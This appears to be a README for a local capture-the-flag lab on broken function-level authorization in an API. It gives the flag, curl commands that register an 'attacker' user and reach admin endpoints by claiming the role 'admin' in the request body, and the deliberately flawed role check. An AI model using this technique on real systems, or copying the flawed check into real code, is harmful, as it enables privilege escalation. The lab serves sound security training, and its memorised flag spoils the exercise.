# Broken Function Level Authorization (BFLA) — Medium

**Category:** 07-api
**Flag:** `FLAG{bfla_medium_ok}`

## Objective

A role check was added. Check where it actually gets its value from.

## Run

```bash
./run.sh   # port 15202
```

## Curl

```bash
curl -s -X POST http://localhost:15202/register -H 'Content-Type: application/json' -d '{"username":"attacker","password":"p"}'
TOKEN=$(curl -s -X POST http://localhost:15202/login -H 'Content-Type: application/json' -d '{"username":"attacker"}' | python3 -c "import sys,json;print(json.load(sys.stdin)['token'])")

curl -s -X POST http://localhost:15202/api/admin/users/1/ban \
  -H "Authorization: Bearer $TOKEN" -H 'Content-Type: application/json' \
  -d '{"role":"admin"}'
curl -s http://localhost:15202/api/admin/flag -H "Authorization: Bearer $TOKEN"
```

## The Bug

```js
if ((req.body && req.body.role) !== 'admin') return res.status(403)...;   // 🚨 self-declared role
```

The "role check" just reads back whatever role you claim in your own
request body — it never looks at the actual role attached to your
authenticated session. Declaring yourself an admin works exactly as
well as being one.
